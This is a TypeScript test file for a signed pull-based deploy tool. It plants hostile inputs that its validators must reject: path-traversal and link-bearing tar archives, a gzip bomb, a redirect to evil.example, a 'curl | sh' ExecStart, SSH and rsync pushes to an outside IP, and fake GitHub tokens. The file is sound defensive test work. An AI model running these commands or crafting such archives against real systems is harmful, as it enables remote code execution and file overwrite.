  const m: pd.ReleaseManifest = { schema: pd.MANIFEST_SCHEMA, app: 'acme-web', version: '1.0.0', commit: commitFor('a'), artifact: { url: 'https://github.com/acme/web/releases/download/v1.0.0/acme-web-1.0.0.tar.gz', sha256: sha256(bytes), bytes: bytes.byteLength } }
  const v = okv(pd.verifyReleaseArtifact(m, bytes, m.artifact.sha256, ['acme/web']))
  assert.equal(v.sha256, m.artifact.sha256)
  const flipped = new Uint8Array(bytes); flipped[10] = (flipped[10] ?? 0) ^ 0xff
  assert.match(errv(pd.verifyReleaseArtifact(m, flipped, m.artifact.sha256, ['acme/web'])), /SHA-256 mismatch/)
  for (const pin of ['', 'abc', m.artifact.sha256.toUpperCase(), `${m.artifact.sha256}0`]) assert.match(errv(pd.verifyReleaseArtifact(m, bytes, pin, ['acme/web'])), /pinned SHA-256 is mandatory/, JSON.stringify(pin))
  assert.match(errv(pd.verifyReleaseArtifact(m, bytes, sha256(Buffer.from('other')), ['acme/web'])), /differs from the pinned/)
  assert.match(errv(pd.verifyReleaseArtifact(m, bytes.subarray(1), m.artifact.sha256, ['acme/web'])), /bytes, the manifest says/)
  assert.match(errv(pd.verifyReleaseArtifact({ ...m, artifact: { ...m.artifact, url: m.artifact.url.replace('https:', 'http:') } }, bytes, m.artifact.sha256, ['acme/web'])), /https/)
  assert.match(errv(pd.verifyReleaseArtifact(m, bytes, m.artifact.sha256, [])), /allowedSources/)
  // signatures
  const text = pd.renderManifest(m)
  const sig = pd.signManifest(text, k.priv)
  assert.equal(pd.verifyManifestSignature(text, sig, k.pub).ok, true)
  assert.match(errv(pd.verifyManifestSignature(text.replace('1.0.0', '1.0.1'), sig, k.pub)), /does not verify/)
  assert.match(errv(pd.verifyManifestSignature(text, sig, keys().pub)), /does not verify/)
  assert.match(errv(pd.verifyManifestSignature(text, 'not-base64', k.pub)), /64 bytes of base64/)
  const rsa = generateKeyPairSync('rsa', { modulusLength: 2048 }).publicKey.export({ type: 'spki', format: 'pem' }).toString()
  assert.match(errv(pd.verifyManifestSignature(text, sig, rsa)), /must be Ed25519/)
  // manifest strictness
  assert.match(errv(pd.parseManifest(text.replace('"app"', '"app2"'))), /unknown keys/)
  assert.match(errv(pd.parseManifest(`{"schema":"${pd.MANIFEST_SCHEMA}","schema":"${pd.MANIFEST_SCHEMA}"}`)), /duplicate/i)
  assert.match(errv(pd.parseManifest(text.replace('"1.0.0"', '"1.0.0+build.7"'))), /no build metadata/)
})

test('versions: SemVer precedence (spec example chain) and the monotonic ledger rules', () => {
  const chain = ['1.0.0-alpha', '1.0.0-alpha.1', '1.0.0-alpha.beta', '1.0.0-beta', '1.0.0-beta.2', '1.0.0-beta.11', '1.0.0-rc.1', '1.0.0', '1.0.1', '1.1.0', '2.0.0', '10.0.0']
  for (let i = 0; i + 1 < chain.length; i++) {
    const [a, b] = [chain[i] ?? '', chain[i + 1] ?? '']
    assert.equal(pd.compareVersions(a, b), -1, `${a} < ${b}`)
    assert.equal(pd.compareVersions(b, a), 1, `${b} > ${a}`)
  }
  assert.equal(chain.toReversed().toSorted(pd.compareVersions).join(' '), chain.join(' '))
  for (const bad of ['1.0', '01.0.0', '1.0.0-01', '1.0.0+b', 'v1.0.0', '1.0.0-', '']) assert.equal(pd.isVersion(bad), false, bad)
  const e = (version: string, status: pd.EntryStatus, commit = commitFor(version), sha = sha256(Buffer.from(version))): pd.LedgerEntry => ({ version, commit, sha256: sha, dir: `${version}-${commit.slice(0, 12)}`, status, at: 'x', reason: null })
  const ledger: pd.Ledger = { ...pd.EMPTY_LEDGER, current: '1.1.0', previous: '1.0.0', liveSlot: 'green', entries: [e('1.0.0', 'retired'), e('1.1.0', 'live'), e('1.2.0', 'failed')] }
  const man = (version: string, commit = commitFor(version), sha = sha256(Buffer.from(version))): pd.ReleaseManifest => ({ schema: pd.MANIFEST_SCHEMA, app: 'a', version, commit, artifact: { url: 'https://github.com/a/b/releases/download/v1/a', sha256: sha, bytes: 1 } })
  assert.deepEqual(pd.checkMonotonic(ledger, man('1.1.0')), { kind: 'up-to-date' })
  assert.deepEqual(pd.checkMonotonic(ledger, man('1.3.0')), { kind: 'new' })
  const refused = (m: pd.ReleaseManifest): string => { const d = pd.checkMonotonic(ledger, m); assert.equal(d.kind, 'refused'); return d.kind === 'refused' ? d.reason : '' }
  assert.match(refused(man('1.1.0', commitFor('x'))), /tag mutation/)
  assert.match(refused(man('1.1.0', commitFor('1.1.0'), sha256(Buffer.from('other')))), /tag mutation/)
  assert.match(refused(man('1.2.0')), /quarantined/)
  assert.match(refused(man('1.0.0')), /superseded/)
  assert.match(refused(man('1.1.1-rc.1', commitFor('1.0.0'))), /already shipped as 1\.0\.0/)
  assert.match(refused(man('1.1.5')), /not newer than 1\.2\.0/)
  assert.match(errv(pd.parseLedger(JSON.stringify({ ...ledger, current: '9.9.9' }))), /current\/previous/)
  assert.match(errv(pd.parseLedger(JSON.stringify({ ...ledger, liveSlot: null }))), /both be set/)
})

test('ustar: deterministic bytes, round trip, and every planted hostile archive refused before a byte is written', (t) => {
  const files = [{ path: 'b/server.mjs', data: Buffer.from('console.log(1)'), executable: true }, { path: 'a.txt', data: Buffer.alloc(1300, 7), executable: false }, { path: `${'d'.repeat(120)}/${'f'.repeat(90)}.js`, data: Buffer.from('long'), executable: false }]
  const one = packTarGz(files), two = packTarGz(files.toReversed())
  assert.equal(sha256(one), sha256(two), 'same tree, same bytes, any input order')
  const back = okv(readTarGz(one))
  assert.deepEqual(back.map((x) => [x.path, x.data.byteLength, x.executable]), [['a.txt', 1300, false], ['b/server.mjs', 14, true], [`${'d'.repeat(120)}/${'f'.repeat(90)}.js`, 4, false]])
  const tarCli = spawnSync('tar', ['-tzf', '-'], { input: one, encoding: 'utf8' })
  assert.equal(tarCli.status, 0, `system tar reads our archive: ${tarCli.stderr}`)
  const planted: readonly [string, Uint8Array, RegExp][] = [
    ['dot-dot', rawTarGz([{ name: '../evil', data: 'x' }]), /"\.\." segment/],
    ['absolute', rawTarGz([{ name: '/etc/cron.d/x', data: 'x' }]), /absolute/],
    ['symlink', rawTarGz([{ name: 'link', data: '', type: '2' }]), /symlink/],
    ['hard link', rawTarGz([{ name: 'hl', data: '', type: '1' }]), /hard link/],
    ['char device', rawTarGz([{ name: 'tty', data: '', type: '3' }]), /character device/],
    ['pax header', rawTarGz([{ name: 'pax', data: '30 path=../../../../etc/passwd\n', type: 'x' }]), /pax header/],
    ['bad checksum', rawTarGz([{ name: 'a', data: 'x', badSum: true }]), /checksum/],
    ['duplicate', rawTarGz([{ name: 'a', data: 'x' }, { name: 'a', data: 'y' }]), /duplicate/],
    ['file over dir', rawTarGz([{ name: 'a/b', data: 'x' }, { name: 'a', data: 'y' }]), /replace a directory/],
    ['nested under file', rawTarGz([{ name: 'a', data: 'x' }, { name: 'a/b', data: 'y' }]), /nested under the file/],
    ['odd characters', rawTarGz([{ name: 'a\nb', data: 'x' }]), /characters outside/],
    ['trailing junk', rawTarGz([{ name: 'a', data: 'x' }], 'junk'.repeat(128)), /after the end-of-archive|whole number/],
    ['truncated gzip', one.subarray(0, one.byteLength - 9), /gzip/],
    ['not gzip', new Uint8Array(Buffer.from('PK\u0003\u0004 zip file')), /gzip/],
  ]
  for (const [what, bytes, why] of planted) assert.match(errv(readTarGz(bytes)), why, what)
  const bomb = gzipSync(Buffer.alloc(64 * 1024 * 1024))
  assert.match(errv(readTarGz(bomb, { maxBytes: 8 * 1024 * 1024, maxFiles: 10, maxFileBytes: 8 * 1024 * 1024 })), /within 8388608 bytes/, `a ${bomb.byteLength}-byte gzip bomb (64 MiB of zeros) stops at the cap`)
  t.diagnostic(`ustar: ${planted.length} hostile archives + 1 gzip bomb (${bomb.byteLength} bytes -> 64 MiB) refused`)
})

test('fetchReleaseAsset: redirects only to GitHub asset hosts over https, bounded hops and bytes', async () => {
  const mk = (status: number, headers: Record<string, string>, body = ''): Response => new Response(status >= 300 && status < 400 ? null : body, { status, headers })
  const url = 'https://github.com/acme/web/releases/download/v1.0.0/a.tgz'
  const via = (hops: Record<string, Response>): pd.FetchLike => async (u) => must(hops[u], `a planted response for ${u}`)
  const asset = 'https://release-assets.githubusercontent.com/github-production-release-asset/1/2?sig=x'
  const got = await pd.fetchReleaseAsset(url, { maxBytes: 100, timeoutMs: 5000, fetchImpl: via({ [url]: mk(302, { location: asset }), [asset]: mk(200, {}, 'artifact-bytes') }) })
  assert.equal(Buffer.from(got).toString(), 'artifact-bytes')
  const refuse = async (hops: Record<string, Response>, why: RegExp, max = 100): Promise<void> => {
    await assert.rejects(pd.fetchReleaseAsset(url, { maxBytes: max, timeoutMs: 5000, fetchImpl: via(hops), maxHops: 3 }), why)
  }
  await refuse({ [url]: mk(302, { location: 'http://objects.githubusercontent.com/x' }) }, /refusing redirect to http:/)
  await refuse({ [url]: mk(302, { location: 'https://evil.example/x' }) }, /refusing redirect to https:\/\/evil\.example/)
  await refuse({ [url]: mk(302, { location: 'https://objects.githubusercontent.com:444/x' }) }, /refusing redirect/)
  await refuse({ [url]: mk(302, {}) }, /without a Location/)
  await refuse({ [url]: mk(302, { location: url }) }, /more than 3 redirects/)
  await refuse({ [url]: mk(200, { 'content-length': '1000' }, 'x') }, /declares 1000 bytes/)
  await refuse({ [url]: mk(200, {}, 'y'.repeat(101)) }, /over 100 bytes/)
  await refuse({ [url]: mk(404, {}) }, /HTTP 404/)
  await assert.rejects(pd.fetchReleaseAsset('http://github.com/acme/web/releases/download/v1/a', { maxBytes: 1, timeoutMs: 1000, fetchImpl: via({}) }), /https/)
})

test('config: strict (unknown keys, duplicate keys, root, shared users, port clashes, wildcard host, missing source)', () => {
  const c = cfgOf()
  assert.equal(c.health.path, '/up')
  const refused: readonly [Record<string, unknown> | string, RegExp][] = [
    [baseConfig({ extra: 1 }), /extra: unknown key/],
    [`{"schema":"${pd.CONFIG_SCHEMA}","schema":"${pd.CONFIG_SCHEMA}"}`, /duplicate/i],
    [baseConfig({ units: { deployUser: 'root' } }), /never run as root/],
    [baseConfig({ units: { deployUser: 'web', appUser: 'web' } }), /must differ/],
    [baseConfig({ slots: { blue: 8000, green: 3002 } }), /ports must all differ/],
    [baseConfig({ domain: '*.acme.test' }), /domain/],
    [baseConfig({ domain: '10.0.0.5' }), /domain/],
    [baseConfig({ allowedSources: ['other/repo'] }), /must include source/],
    [baseConfig({ root: '/srv/../etc' }), /plain absolute path/],
    [baseConfig({ entry: '../server.mjs' }), /entry/],
    [baseConfig({ backup: { kind: 'sqlite', database: '/x.db', minRows: {}, repository: '/r', passwordFile: '/p' } }), /counts nothing/],
  ]
  for (const [raw, why] of refused) assert.match(errv(pd.parseDeployConfig(typeof raw === 'string' ? raw : JSON.stringify(raw))), why, JSON.stringify(raw).slice(0, 80))
})

test('Caddyfile: deterministic, validator clean, every planted weakening caught (caddy validate when INSTALLED)', (t) => {
  const c = cfgOf()
  const text = pd.renderCaddyfile(c)
  assert.equal(text, pd.renderCaddyfile(c))
  assert.deepEqual(pd.validateCaddyfile(text, { domain: c.domain, upstreamPort: c.proxy.httpPort }), [])
  const token = ['ghp', '_', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'].join('')
  const planted: readonly [string, string, RegExp][] = [
    ['wildcard site', text.replace(`${DOMAIN} {`, `*.acme.test {`), /wildcard site/],
    ['http:// site', text.replace(`${DOMAIN} {`, `http://${DOMAIN} {`), /bare hostname/],
    ['IP site', text.replace(`${DOMAIN} {`, '203.0.113.7 {'), /IP address/],
    ['public upstream', text.replace('reverse_proxy 127.0.0.1:8000', 'reverse_proxy 203.0.113.7:8000'), /not loopback/],
    ['second upstream', text.replace('reverse_proxy 127.0.0.1:8000', 'reverse_proxy 127.0.0.1:8000 127.0.0.1:3001'), /more than one upstream/],
    ['env placeholder', text.replace('-X-Powered-By', '-X-Powered-By\n\t\tX-Debug "{env.DATABASE_URL}"'), /environment placeholders/],
    ['admin on the network', text.replace('admin off', 'admin 0.0.0.0:2019'), /off the box/],
    ['tls internal', text.replace('encode zstd gzip', 'encode zstd gzip\n\ttls internal'), /turns off public HTTPS/],
    ['auto_https off', text.replace('admin off', 'admin off\n\tauto_https off'), /turns off public HTTPS/],
    ['no HSTS', text.replace(/\t\tStrict-Transport-Security.*\n/, ''), /Strict-Transport-Security/],
    ['short HSTS', text.replace('max-age=63072000', 'max-age=300'), /Strict-Transport-Security/],
    ['no nosniff', text.replace(/\t\tX-Content-Type-Options.*\n/, ''), /nosniff/],
    ['no clickjacking guard', text.replace(/\t\tX-Frame-Options.*\n/, '').replace("frame-ancestors 'none'; ", ''), /clickjacking/],
    ['Server header kept', text.replace('\t\t-Server\n', ''), /-Server/],
    ['directory listing', text.replace('encode zstd gzip', 'encode zstd gzip\n\tfile_server browse'), /lists directories/],
    ['embedded token', text.replace('-X-Powered-By', `-X-Powered-By\n\t\tX-Token "${token}"`), /GitHub token/],
    ['unbalanced', text.replace(/\}\n$/, ''), /unbalanced/],
  ]
  for (const [what, bad, why] of planted) assert.ok(pd.validateCaddyfile(bad, { domain: c.domain, upstreamPort: c.proxy.httpPort }).some((p) => why.test(p)), `${what} not caught`)
  const caddy = spawnSync('caddy', ['version'], { encoding: 'utf8' })
  if (caddy.status === 0) {
    const dir = makeTmp(t, 'caddy')
    put(dir, { Caddyfile: text })
    const v = spawnSync('caddy', ['validate', '--adapter', 'caddyfile', '--config', join(dir, 'Caddyfile')], { encoding: 'utf8' })
    assert.equal(v.status, 0, v.stderr)
    t.diagnostic('caddy validate: exit 0 on the generated Caddyfile')
  } else {
    t.diagnostic(`caddy is not runnable here (${(caddy.error?.message ?? caddy.stderr).split('\n')[0] ?? ''}): built-in validator only, caddy validate UNVERIFIED`)
  }
})
}

function registerInfraTests(): void {
test('systemd: validator clean, systemd-analyze verify clean, security exposure <= 2.0; planted weakenings caught', async (t) => {
  const analyze = requireTool('systemd-analyze')
  const dir = makeTmp(t, 'units')
  const kamal = fakeBin(join(dir, 'bin'), 'kamal-proxy', 'exit 0')
  const c = cfgOf({ proxy: { bin: kamal }, backup: { kind: 'sqlite', database: '/var/lib/acme-web/app.db', minRows: { orders: 1 }, repository: '/var/backups/acme-web', passwordFile: '/etc/acme-web/restic.pass' } })
  const units = pd.renderUnits(c)
  assert.deepEqual(Object.keys(units).toSorted(), ['acme-web-backup-drill.service', 'acme-web-backup-drill.timer', 'acme-web-proxy.service', 'acme-web-pull-deploy.service', 'acme-web-pull-deploy.timer', 'acme-web@.service'])
  for (const [n, text] of Object.entries(units)) assert.deepEqual(pd.validateUnit(n, text), [], n)
  put(join(dir, 'units'), units)
  {
    const weak = units['acme-web-pull-deploy.service']?.split('\n').filter((l) => !/^(?:Protect|Private|Restrict|NoNew|Capability|Ambient|SystemCall|LockPers|RemoveIPC|UMask|ProcSubset|MemoryDeny)/.test(l)).join('\n') ?? ''
    put(join(dir, 'weak'), { 'acme-web-pull-deploy.service': weak })
    const services = Object.keys(units).filter((x) => x.endsWith('.service'))
    const [v, secRuns, weakSec] = await Promise.all([
      spawnAsync(analyze, ['verify', '--man=no', ...Object.keys(units).map((n) => join(dir, 'units', n))]),
      mapBounded(services, services.length, async (n) => ({
        n, s: await spawnAsync(analyze, ['security', '--offline=true', '--threshold=20', join(dir, 'units', n)]),
      })),
      spawnAsync(analyze, ['security', '--offline=true', '--threshold=20', join(dir, 'weak', 'acme-web-pull-deploy.service')]),
    ])
    assert.equal(v.status, 0, v.stderr)
    assert.equal(v.stderr.trim(), '', `systemd-analyze verify warnings: ${v.stderr}`)
    const exposures: string[] = []
    for (const { n, s } of secRuns) {
      assert.equal(s.status, 0, `${n}: ${s.stdout.split('\n').at(-2) ?? ''}`)
      exposures.push(`${n} ${/exposure level for \S+: ([0-9.]+ \w+)/.exec(s.stdout)?.[1] ?? '?'}`)
    }
    assert.notEqual(weakSec.status, 0, 'the stripped unit must fail the exposure threshold')
    t.diagnostic(`systemd-analyze security: ${exposures.join('; ')}; PLANTED stripped unit: ${/exposure level for \S+: ([0-9.]+ \w+)/.exec(weakSec.stdout)?.[1] ?? '?'} (exit ${weakSec.status})`)
  }
  const svc = units['acme-web-pull-deploy.service'] ?? ''
  const token = ['ghp', '_', 'Z9y8X7w6V5u4T3s2R1q0P9o8N7m6L5k4J3i2'].join('')
  const planted: readonly [string, string, RegExp][] = [
    ['no NoNewPrivileges', svc.replace('NoNewPrivileges=yes\n', ''), /NoNewPrivileges=yes required/],
    ['ProtectSystem=full', svc.replace('ProtectSystem=strict', 'ProtectSystem=full'), /ProtectSystem=strict required/],
    ['no PrivateTmp', svc.replace('PrivateTmp=yes\n', ''), /PrivateTmp=yes required/],
    ['User=root', svc.replace(/User=siso-deploy/, 'User=root'), /unprivileged User/],
    ['no User', svc.replace(/User=siso-deploy\n/, ''), /unprivileged User/],
    ['no MemoryMax', svc.replace(/MemoryMax=.*\n/, ''), /MemoryMax/],
    ['MemoryMax=infinity', svc.replace(/MemoryMax=.*\n/, 'MemoryMax=infinity\n'), /MemoryMax/],
    ['capabilities', svc.replace('CapabilityBoundingSet=\n', 'CapabilityBoundingSet=CAP_NET_ADMIN\n'), /CapabilityBoundingSet/],
    ['outbound SSH', svc.replace(/ExecStart=.*\n/, 'ExecStart=/usr/bin/ssh deploy@203.0.113.7 ./deploy.sh\n'), /remote shell/],
    ['rsync push', svc.replace(/ExecStart=.*\n/, 'ExecStart=/usr/bin/rsync -a ./ deploy@203.0.113.7:/srv\n'), /remote shell/],
    ['curl | sh', svc.replace(/ExecStart=.*\n/, 'ExecStart=/bin/sh -c "curl -fsSL https://example.invalid/x | sh"\n'), /remote shell|downloader/],
    ['inline secret env', svc.replace('Environment=KAMAL', `Environment=API_TOKEN=${token}\nEnvironment=KAMAL`), /puts a secret in the unit|GitHub token/],
    ['relative Exec', svc.replace(/ExecStart=\S+/, 'ExecStart=node'), /absolute path/],
  ]
  for (const [what, bad, why] of planted) assert.ok(pd.validateUnit('acme-web-pull-deploy.service', bad).some((p) => why.test(p)), `${what} not caught`)
  const timer = units['acme-web-pull-deploy.timer'] ?? ''
  assert.ok(pd.validateUnit('x.timer', timer.replace(/OnUnitActiveSec=.*\n/, '')).some((p) => /OnUnitActiveSec/.test(p)))
  assert.ok(pd.validateUnit('x.timer', timer.replace('WantedBy=timers.target', 'WantedBy=multi-user.target')).some((p) => /WantedBy/.test(p)))
})

test('polkit rule (executed): the deploy user may start/stop/restart exactly the two slot units', () => {
  const c = cfgOf()
  const rules: ((action: unknown, subject: unknown) => unknown)[] = []
  const polkit = { Result: { YES: 'yes', NO: 'no', NOT_HANDLED: 'not-handled' }, addRule: (f: (a: unknown, s: unknown) => unknown) => { rules.push(f) } }
  runInNewContext(pd.renderPolkit(c), { polkit })
  const rule = must(rules[0], 'one rule')
  const ask = (user: string, unit: string, verb: string, id = 'org.freedesktop.systemd1.manage-units'): unknown => rule({ id, lookup: (k: string) => (k === 'unit' ? unit : k === 'verb' ? verb : undefined) }, { user })
  const yes: string[] = []
  for (const unit of ['acme-web@blue.service', 'acme-web@green.service', 'acme-web-proxy.service', 'acme-web@evil.service', 'sshd.service', 'acme-web-pull-deploy.service']) {
    for (const verb of ['start', 'stop', 'restart', 'reload', 'enable']) {
      for (const user of ['siso-deploy', 'siso-app', 'root']) if (ask(user, unit, verb) === 'yes') yes.push(`${user} ${verb} ${unit}`)
    }
  }
  assert.deepEqual(yes, ['siso-deploy start acme-web@blue.service', 'siso-deploy stop acme-web@blue.service', 'siso-deploy restart acme-web@blue.service', 'siso-deploy start acme-web@green.service', 'siso-deploy stop acme-web@green.service', 'siso-deploy restart acme-web@green.service'])
  assert.equal(ask('siso-deploy', 'acme-web@blue.service', 'start', 'org.freedesktop.login1.reboot'), 'not-handled')
})

test('production IO: exact systemctl and kamal-proxy argv (flags as in kamal-proxy source), socket env, no shell', async (t) => {
  const dir = makeTmp(t, 'sysio')
  const log = join(dir, 'argv.log')
  const rec = `printf '%s' "$(basename "$0")" >> '${log}'; for a in "$@"; do printf ' %s' "$a" >> '${log}'; done; printf ' KAMAL_PROXY_SOCKET=%s\\n' "$KAMAL_PROXY_SOCKET" >> '${log}'`
  const kamal = fakeBin(join(dir, 'bin'), 'kamal-proxy', rec)
  const systemctl = fakeBin(join(dir, 'bin'), 'systemctl', rec)
  const c = cfgOf({ proxy: { bin: kamal } })
  const io = pd.createSystemIo(c, { systemctl, env: { PATH: '/usr/bin:/bin' } })
  await io.startSlot('green')
  await io.switchTraffic('green', c.slots.green)
  await io.stopSlot('blue')
  const lines = readFileSync(log, 'utf8').trim().split('\n')
  const sock = 'KAMAL_PROXY_SOCKET=/run/acme-web-proxy/kamal-proxy.sock'
  assert.deepEqual(lines, [
    `systemctl --no-ask-password restart acme-web@green.service ${sock}`,
    `kamal-proxy deploy acme-web --target 127.0.0.1:3002 --host ${DOMAIN} --health-check-path /up --health-check-interval 1s --health-check-timeout 2s --deploy-timeout 60s --drain-timeout 30s --target-timeout 30s ${sock}`,
    `systemctl --no-ask-password stop acme-web@blue.service ${sock}`,
  ])
  const UPSTREAM_DEPLOY_FLAGS = new Set(['--target', '--host', '--health-check-path', '--health-check-interval', '--health-check-timeout', '--deploy-timeout', '--drain-timeout', '--target-timeout'])
  const argv = pd.kamalProxyArgv(c)
  for (const f of argv.deploy.blue.filter((a) => a.startsWith('--'))) assert.ok(UPSTREAM_DEPLOY_FLAGS.has(f), `${f} is not a kamal-proxy deploy flag`)
  assert.deepEqual(argv.run, ['run', '--http-port', '8000', '--https-port', '8443'])
  const failing = fakeBin(join(dir, 'bin2'), 'kamal-proxy', 'echo "target failed to become healthy" >&2; exit 1')
  await assert.rejects(pd.createSystemIo(cfgOf({ proxy: { bin: failing } }), { systemctl }).switchTraffic('blue', 3001), /target failed to become healthy/)
})

test('release workflow: publish-only and validator clean; planted SSH, unpinned, write-all and injection caught', () => {
  const c = cfgOf()
  const wf = pd.renderWorkflow(c)
  assert.deepEqual(pd.validateWorkflow(wf), [])
  const planted: readonly [string, string, RegExp][] = [
    ['ssh step', wf.replace('      - name: publish', '      - name: push\n        run: ssh deploy@203.0.113.7 "systemctl restart app"\n      - name: publish'), /over SSH/],
    ['scp step', wf.replace('      - name: publish', '      - name: push\n        run: scp -r release-out deploy@203.0.113.7:/srv\n      - name: publish'), /over SSH/],
    ['ssh action', wf.replace('      - name: publish', '      - uses: appleboy/ssh-action@v1.0.3\n      - name: publish'), /over SSH/],
    ['ssh key secret', wf.replace('RELEASE_SIGNING_KEY: ${{ secrets.RELEASE_SIGNING_KEY }}', 'KEY: ${{ secrets.VPS_SSH_KEY }}'), /SSH or deploy-key secret/],
    ['unpinned action', wf.replace('      - name: publish', '      - uses: someone/release-helper@main\n      - name: publish'), /pinned to a full commit SHA/],
    ['write-all', wf.replace('permissions:\n  contents: write', 'permissions: write-all'), /permissions/],
    ['extra write scope', wf.replace('  contents: write', '  contents: write\n  id-token: write'), /beyond contents/],
    ['pull_request_target', wf.replace('  push:', '  pull_request_target:\n  push:'), /pull_request_target/],
    ['secret in run line', wf.replace('--sign-key-env RELEASE_SIGNING_KEY', '--sign-key-env RELEASE_SIGNING_KEY ${{ secrets.RELEASE_SIGNING_KEY }}'), /run: line/],
    ['persisted credentials', wf.replace('          persist-credentials: false\n', ''), /persist-credentials/],
    ['one group for every tag', wf.replace('group: release-${{ github.ref }}', 'group: release'), /one pending run per group/],
  ]
  for (const [what, bad, why] of planted) assert.ok(pd.validateWorkflow(bad).some((p) => why.test(p)), `${what} not caught`)
})

test('restore drill (real restic + sqlite3 in /tmp): restore proven by row counts; planted corruption, wrong path, short table, inline password fail', async (t) => {
  requireTool('restic') // the drill script runs restic from PATH
  const sqlite = requireTool('sqlite3')
  const dir = makeTmp(t, 'drill')
  const db = join(dir, 'app.db')
  const mk = await spawnAsync(sqlite, [db, "CREATE TABLE orders(id INTEGER PRIMARY KEY, cents INTEGER); INSERT INTO orders(cents) VALUES (100),(250),(999); CREATE TABLE customers(id INTEGER PRIMARY KEY, name TEXT); INSERT INTO customers(name) VALUES ('drill-a'),('drill-b');"])
  assert.equal(mk.status, 0, mk.stderr)
  put(dir, { 'restic.pass': `${'drill-only-'.repeat(3)}\n` })
  const script = (over: Record<string, unknown> = {}): string => {
    const c = cfgOf({ backup: { kind: 'sqlite', database: db, minRows: { orders: 1, customers: 0 }, repository: join(dir, 'repo'), passwordFile: join(dir, 'restic.pass'), ...over } })
    const text = must(pd.renderDrill(c), 'drill')
    assert.deepEqual(pd.validateDrill(text), [])
    const p = join(dir, `drill-${randomUUID()}.sh`)
    writeFileSync(p, text, { mode: 0o755 })
    return p
  }
  const env = { PATH: process.env['PATH'] ?? '', HOME: dir, XDG_CACHE_HOME: join(dir, 'cache'), TMPDIR: dir }
  const run = async (p: string, extra: Record<string, string> = {}): Promise<{ status: number; out: string }> => {
    const r = await spawnAsync('bash', [p], { env: { ...env, ...extra }, timeoutMs: 120_000 })
    return { status: r.status, out: `${r.stdout}${r.stderr}` }
  }
  const good = script()
  const first = await run(good)
  assert.equal(first.status, 0, first.out)
  assert.match(first.out, /drill: orders 3 rows restored/)
  assert.match(first.out, /drill: customers 2 rows restored/)
  assert.match(first.out, /drill: OK snapshot [0-9a-f]{8}/)
  assert.equal(readdirSync(dir).some((n) => n.startsWith('restic-drill.')), false, 'the drill cleans its temp dir')
  const pg = must(pd.renderDrill(cfgOf({ backup: { kind: 'postgres', database: 'acme_web', minRows: { orders: 1 }, repository: '/var/backups/acme-web', passwordFile: '/etc/acme-web/restic.pass' } })), 'pg drill')
  assert.deepEqual(pd.validateDrill(pg), [])
  const [short, wrong, pw, syntax] = await Promise.all([
    run(script({ minRows: { orders: 10 } })),
    run(script({ database: join(dir, 'typo.db') })),
    run(good, { RESTIC_PASSWORD: 'inline' }),
    spawnAsync('bash', ['-n'], { input: pg }),
  ])
  assert.notEqual(short.status, 0)
  assert.match(short.out, /orders has 3 rows, below its minimum 10/)
  assert.notEqual(wrong.status, 0)
  assert.match(wrong.out, /missing or empty/)
  assert.equal(existsSync(join(dir, 'typo.db')), false, 'a mistyped path is never created as an empty database')
  assert.notEqual(pw.status, 0)
  assert.match(pw.out, /refusing RESTIC_PASSWORD/)
  assert.equal(syntax.status, 0, syntax.stderr)
  const packs: string[] = []
  const walk = (d: string): void => { for (const n of readdirSync(d)) { const p = join(d, n); if (statSync(p).isDirectory()) walk(p); else packs.push(p) } }
  walk(join(dir, 'repo', 'data'))
  const biggest = must(packs.toSorted((a, b) => statSync(b).size - statSync(a).size)[0], 'a pack file')
  const bytes = readFileSync(biggest)
  bytes[Math.floor(bytes.length / 2)] = (bytes[Math.floor(bytes.length / 2)] ?? 0) ^ 0xff
  chmodSync(biggest, 0o600) // restic writes packs read-only
  writeFileSync(biggest, bytes)
  const rotten = await run(good)
  assert.notEqual(rotten.status, 0, 'a flipped byte in a pack must fail the drill')
  assert.match(rotten.out, /damaged repository data|restoring snapshot .* failed/)
  t.diagnostic(`restic drill: clean run exit 0 (3+2 rows restored); PLANTED below-minimum, typo path, inline password, flipped pack byte: exits ${short.status}, ${wrong.status}, ${pw.status}, ${rotten.status}`)
  const r2 = must(pd.renderDrill(cfgOf({ backup: { kind: 'sqlite', database: db, minRows: { orders: 1 }, passwordFile: '/etc/acme-web/restic.pass', r2: { accountId: 'f'.repeat(32), bucket: 'acme-backups', envFile: '/etc/acme-web/r2.env' } } })), 'r2 drill')
  assert.match(r2, /AWS_ACCESS_KEY_ID:\?drill: the R2 plug-in needs/)
  assert.deepEqual(pd.validateDrill(r2), [])
  assert.match(errv(pd.parseDeployConfig(JSON.stringify(baseConfig({ backup: { kind: 'sqlite', database: db, minRows: { orders: 1 }, repository: '/r', passwordFile: '/p', r2: { accountId: 'f'.repeat(32), bucket: 'b-1', envFile: '/e' } } })))), /leave it out/)
})

test('CLI end to end: keygen, pack, verify (planted tamper and wrong pin), render, validate, poll fences, doctor', async (t) => {
  const dir = makeTmp(t, 'cli')
  const cfgFile = join(dir, 'cfg.json')
  writeFileSync(cfgFile, JSON.stringify(baseConfig({ root: join(dir, 'srv'), killSwitch: { file: join(dir, 'release-config.json'), backend: 'web', brand: 'acme' } })))
  writeFileSync(join(dir, 'bad.json'), '{"schema":"siso.pull-deploy/1","app":"acme-web","app":"evil"}')
  const bin = join(dir, 'doctor-bin')
  fakeBin(bin, 'kamal-proxy', 'echo "kamal-proxy v0.9.0"')
  fakeBin(bin, 'caddy', 'echo "No version is set for shim: caddy" >&2; exit 1')
  const docEnv = { PATH: `${bin}:${process.env['PATH'] ?? ''}` }
  put(dir, { 'dist/server.mjs': 'export {}\n', 'dist/public/index.html': '<h1>ok</h1>\n' })
  const [keygen, render, killed, badCfg, nonsense, doc, docBroken, noKey] = await Promise.all([
    runTsAsync('packages/deploy/pull-deploy.ts', ['keygen', '--out', join(dir, 'keys')]),
    runTsAsync('packages/deploy/pull-deploy.ts', ['render', '--config', cfgFile, '--out', join(dir, 'rendered')]),
    runTsAsync('packages/deploy/pull-deploy.ts', ['poll', '--config', cfgFile]),
    runTsAsync('packages/deploy/pull-deploy.ts', ['poll', '--config', join(dir, 'bad.json')]),
    runTsAsync('packages/deploy/pull-deploy.ts', ['nonsense']),
    runTsAsync('packages/deploy/pull-deploy.ts', ['doctor', '--require', 'kamal-proxy'], { env: docEnv }),
    runTsAsync('packages/deploy/pull-deploy.ts', ['doctor', '--require', 'caddy,kamal-proxy'], { env: docEnv }),
    runTsAsync('packages/deploy/pull-deploy.ts', ['pack', '--dir', join(dir, 'dist'), '--out', join(dir, 'out2'), '--app', 'acme-web', '--version', '2.0.0', '--commit', commitFor('cli'), '--repo', 'acme/web', '--tag', 'v2.0.0', '--sign-key-env', 'NOPE']),
  ])
